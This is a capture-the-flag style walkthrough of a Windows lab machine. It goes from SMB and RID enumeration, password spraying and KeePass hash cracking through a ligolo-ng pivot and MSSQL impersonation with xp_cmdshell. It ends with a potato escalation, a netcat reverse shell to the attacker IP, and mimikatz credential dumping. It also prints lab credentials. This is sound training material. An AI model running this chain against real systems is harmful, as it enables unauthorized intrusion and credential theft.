# **New Hire (HSM) windows** 

## Enumeration 

```bash 
nmap -sC -sV -A -T4 10.1.96.198 
```

```bash
xypher@kali:~/Desktop/hacksmarter/new_hire/lab$ nmap -sC -sV -A -T4 10.1.96.198 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-18 04:33 -0500
Nmap scan report for 10.1.96.198
Host is up (0.29s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-18T09:34:23+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time: 
|   date: 2026-12-18T09:34:04
|_  start_date: N/A

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   283.87 ms 10.200.0.1
2   ...
3   284.11 ms 10.1.96.198

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 70.28 seconds
```

## Getting a hosts file 

```bash
 nxc smb 10.1.96.198 -u '' -p '' --generate-hosts-file 1hosts.txt
```

## Checking for SMB guest connection 

```bash
nxc smb 10.1.96.198 -u 'Guest' -p '' --shares 
```

<img width="1519" height="259" alt="image" src="https://github.com/user-attachments/assets/732cf20f-05b3-4847-aef5-9260bd55d2b5" />



## Using rid-brute to dump users 

```bash
nxc smb 10.1.96.198 -u 'Guest' -p '' --rid-brute
```

<img width="1519" height="287" alt="image" src="https://github.com/user-attachments/assets/7603aae1-d1c7-472e-a91a-8432fa40aa4d" />


## Connecting through smb since we have Read access to HR 

```bash
smbclient //10.1.96.198/HR -N
```

<img width="835" height="628" alt="image" src="https://github.com/user-attachments/assets/44d7d352-754c-446c-8eed-1d6d8cc94006" />


## Also use Dir list to list the files 

downloading all the files there 

```bash
smb: \> recurse ON
smb: \> mget *
```

<img width="1246" height="179" alt="image" src="https://github.com/user-attachments/assets/7cb6a12d-a0e2-49bb-a745-3bfc42847adc" />



After Reviewing the files we got a temporary password for user 

```bash
MegaCorp2026!
```

<img width="881" height="355" alt="image" src="https://github.com/user-attachments/assets/366dd1ac-3c11-4192-8006-3fc80a635ed4" />


Password spraying by the username list and temporary password 

```bash
nxc rdp 10.1.96.198 -u user.txt -p 'MegaCorp2026!'
```

Got tim.torner password 

```bash
xypher@kali:~/Desktop/hacksmarter/new_hire/lab$ nxc rdp 10.1.96.198 -u user.txt -p 'MegaCorp2026!' 
RDP           10.1.96.198     3389   WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (nla:True)
RDP           10.1.96.198     3389   WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
```

Checking the shares 

```bash
nxc smb 10.1.96.198 -u 'tim.torner' -p 'MegaCorp2026!' --shares 
```

<img width="1519" height="260" alt="image" src="https://github.com/user-attachments/assets/5c062da7-b29a-4521-a441-a0fdf3603bbf" />


Since we have read access to the IT connecting through smb client 

```bash
smbclient //10.1.96.198/IT -U tim.torner%MegaCorp2026!
```

<img width="1050" height="315" alt="image" src="https://github.com/user-attachments/assets/f53b99cf-4fe3-47fc-81ef-dbe55bfea3d6" />


Downloaded files 

<img width="1054" height="238" alt="image" src="https://github.com/user-attachments/assets/19dc22f4-dc2f-4bd9-b3a0-4cdfbedf8fbf" />


Opened the Database using keepassxc and it is password protected 

<img width="806" height="631" alt="image" src="https://github.com/user-attachments/assets/cdf43963-49de-4878-a7f7-a0741718a0ea" />


generating the password hash using john 

```bash
keepass2john Database.kdb > hash.txt
```

<img width="1518" height="563" alt="image" src="https://github.com/user-attachments/assets/af0548fa-2daa-46f8-a461-1bcb086a46a2" />


Cracking the password using john 

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

<img width="1169" height="287" alt="image" src="https://github.com/user-attachments/assets/b16c5423-2ad8-45da-8b30-50ec508bf583" />


Accessed the database 

I changed the password to pwned123

<img width="1343" height="732" alt="image" src="https://github.com/user-attachments/assets/a65dfd0c-72ca-4d6b-bba3-add6216c76ce" />


checking --shares checked all other users but only got access to this account  

```bash
nxc smb 10.1.96.198 -u 'Fred.Green' -p '7ERRI9Q0YEfvJYF' --shares 
```

<img width="1515" height="255" alt="image" src="https://github.com/user-attachments/assets/c203dfbd-f3e4-4042-8119-3b3affc4a152" />


since we have read and write access to the IT connecting thorough Smbclient 

```bash
smbclient //10.1.96.198/IT -U Fred.Green%7ERRI9Q0YEfvJYF
```

<img width="1160" height="317" alt="image" src="https://github.com/user-attachments/assets/1fd4b85d-aef8-47fb-9d39-8a20cd4a2f92" />


using evil-winrm to connect to the target cuz i cant do anything using smb 

```bash
evil-winrm -u 'Fred.Green' -p '7ERRI9Q0YEfvJYF' -i 10.1.96.198 
```

<img width="1312" height="572" alt="image" src="https://github.com/user-attachments/assets/795e4306-b4fb-4f97-aac2-bfb02077f5c3" />


we gotta SQL server running on the target machine cannot access it from our permissions.

<img width="783" height="356" alt="image" src="https://github.com/user-attachments/assets/acbb0901-37ba-4431-8ab8-92e779587887" />


since we have sql server uploading the ligolo-ng agent to the target 

setting up a python server on the directory where ligolo agent is at 

```bash
python3 -m http.server 8080
```

<img width="835" height="224" alt="image" src="https://github.com/user-attachments/assets/b9ccfd9a-cd26-4014-9427-d787ae119492" />


Uploading the file through my machine (python server) to the target machine 

```powershell
iwr "http://10.200.145.153:8080/agent.exe" -o agent.exe
```

syntax 

```powershell
iwr http://yourip:port/agent.exe -o agent.exe
```

<img width="825" height="226" alt="image" src="https://github.com/user-attachments/assets/76dadfa3-7918-484c-8bea-eb77895aac08" />


Running the agent in the target machine 

```powershell
.\agent.exe -connect 10.200.145.153:11601 -ignore-cert
```

<img width="943" height="216" alt="image" src="https://github.com/user-attachments/assets/c14e7981-33e9-460a-bdc1-0afba6ae3222" />


After that in ligolo-ng u can see the connection 

```bash
sudo ./proxy --selfcert
```

<img width="946" height="424" alt="image" src="https://github.com/user-attachments/assets/8fddc023-3826-4b63-9455-0bd8d62bf9be" />


reviewing the current session and the route list from the target to me 

```bash
session
route_list
```

<img width="945" height="356" alt="image" src="https://github.com/user-attachments/assets/4bb687f6-f4e4-4ef7-9a8d-871482cd399b" />


Creating a interface name newhire and checking th route list

```bash
ifcreate --name newhire
route_list
```

<img width="804" height="307" alt="image" src="https://github.com/user-attachments/assets/1fd0cdac-c5f0-4ae9-b5ae-f6e9f90638c1" />


```bash
route_add --name newhire --route 240.0.0.1/32

tunnel_start --tun newhire
```

<img width="1089" height="326" alt="image" src="https://github.com/user-attachments/assets/49b655ab-c387-4646-9b48-cafd5b4308cf" />


ok now we have complete access to the internal network to make sure our connection is up I'm trying a ping 240.0.0.1 to confirm the connection 

<img width="698" height="350" alt="image" src="https://github.com/user-attachments/assets/b6da538b-0f4c-4364-b287-734a7dc41616" />


Now running a nmap or rustscan to enumerate the internal network 

```bash
xypher@kali:~/Desktop/hacksmarter/new_hire/lab$ nmap -sC -A 240.0.0.1           
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-18 11:08 -0500
Nmap scan report for 240.0.0.1
Host is up (0.19s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds?
1433/tcp open  ms-sql-s      Microsoft SQL Server  17.00.1000.00
| ms-sql-ntlm-info: 
|   240.0.0.1\SQLEXPRESS: 
|     Target_Name: WIN-0MTGMLVOBBO
|     NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|     NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|     DNS_Domain_Name: WIN-0MTGMLVOBBO
|     DNS_Computer_Name: WIN-0MTGMLVOBBO
|_    Product_Version: 10.0.20348
|_ssl-date: 2026-12-18T16:10:00+00:00; 0s from scanner time.
| ms-sql-info: 
|   240.0.0.1\SQLEXPRESS: 
|     Instance name: SQLEXPRESS
|     Version: 
|       name: Microsoft SQL Server 
|       number: 17.00.1000.00
|       Product: Microsoft SQL Server 
|     TCP port: 1433
|_    Clustered: false
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-18T14:09:50
|_Not valid after:  2056-12-18T14:09:50
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
|_ssl-date: 2026-12-18T16:09:59+00:00; -1s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-18T16:09:43
|_  start_date: N/A

TRACEROUTE
HOP RTT       ADDRESS
1   186.22 ms 240.0.0.1

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 76.11 seconds

```

Trying to establish a connection using mssqlclient from impacket-mssqlclient

```bash
impacket-mssqlclient Fred.Green:7ERRI9Q0YEfvJYF@240.0.0.1 -windows-auth
```

<img width="1201" height="248" alt="image" src="https://github.com/user-attachments/assets/1948fa76-8369-426b-9983-6b1aaa734116" />


version check 

```bash
SELECT @@version;
```

<img width="1185" height="191" alt="image" src="https://github.com/user-attachments/assets/2b291ad8-46ea-45b4-b4a1-938f14e61257" />



Checking the current users server and database permissions 

```sql
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```

```sql
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```

<img width="1007" height="252" alt="image" src="https://github.com/user-attachments/assets/a7713f30-e495-439a-a0b3-9c2e6d06d9ca" />


Listing all the databases on the sql server 

```sql
SELECT name FROM master.dbo.sysdatabases;
```


<img width="908" height="163" alt="image" src="https://github.com/user-attachments/assets/8f05e8f5-1557-4546-b52e-3bf07b4abb2b" />


The user has impersonate permissions so i can use that to do a  privilege escalation 

```sql
exec_as_login sa
```

<img width="1142" height="106" alt="image" src="https://github.com/user-attachments/assets/3461be65-7a29-4d60-a1b3-ab8fba276888" />


Checking the service accounts of the user 

```sql 
SELECT name FROM master..syslogins;
```

<img width="842" height="148" alt="image" src="https://github.com/user-attachments/assets/2727d8aa-f746-4e4f-84ea-7e52c7ec6ac1" />


Enabling XP_cmdshell to execute PowerShell commands and testing the output 

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

```sql
EXEC xp_cmdshell 'whoami';
```

```sql
SQL (sa  dbo@master)> RECONFIGURE;EXEC sp_configure 'show advanced options' , 1;
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> RECONFIGURE;
SQL (sa  dbo@master)> EXEC sp_configure 'xp_cmdshell' , 1;
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'xp_cmdshell' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> RECONFIGURE;
SQL (sa  dbo@master)> EXEC xp_cmdshell 'whoami';
output                     
------------------------   
win-0mtgmlvobbo\sysadmin   
NULL                       
SQL (sa  dbo@master)> 

```

To do the same thing u can use the help menu to find out build in commands if sql query commands are confusing 

<img width="1134" height="531" alt="image" src="https://github.com/user-attachments/assets/4cc7a9e6-de25-46ce-baa2-57c733cd862f" />


since we have xp_cmdshell on the sql server I'm gonna upload a post exploitation tool call Goad potato its basically a privilege escalation tool to escalate the privilege from Fred to administrator  

```bash
xp_cmdshell C:\temp\GODBOY.exe -cmd "C:\temp\nc.exe 10.200.145.153 5555 -e cmd.exe"
```

i renamed goad potato to GODBOY.exe cuz i need a shorter name. what i did was i used a nc -lvnp 
on port 5555 so using that i uploaded the file and run it also along side that i uploaded the nc.exe to it and the same command shows i ran it to get the reverse shell 

<img width="1124" height="507" alt="image" src="https://github.com/user-attachments/assets/20b51e8f-260b-4092-a3e4-da53ac34d802" />


now i got a sysadmin shell 

<img width="420" height="137" alt="image" src="https://github.com/user-attachments/assets/6ea26af4-f754-4b55-8b5a-04a5b14c38db" />


so we can see here all the files i used to setup a python server before and uploaded the mimikatz.exe 

<img width="556" height="206" alt="image" src="https://github.com/user-attachments/assets/7c0d702b-d3ad-49d0-acba-dd4af4da1674" />


run Mimikatz 

```powershell
powershell
./mimikatz 
```

```powershell

sekurlsa::logonpasswords
token::elevate
lsadump::secrets

```

<img width="1473" height="699" alt="image" src="https://github.com/user-attachments/assets/f0858f48-72bf-4024-a375-0326c39bc9ea" />


Credentials 

```powershell
Secret  : _SC_MSSQL$SQLEXPRESS / service 'MSSQL$SQLEXPRESS' with username : .\sysadmin
cur/text: RRxcgEJSpZPnQAR90
old/text: RRxcgEJSpZPnQAR90
```

Its done 

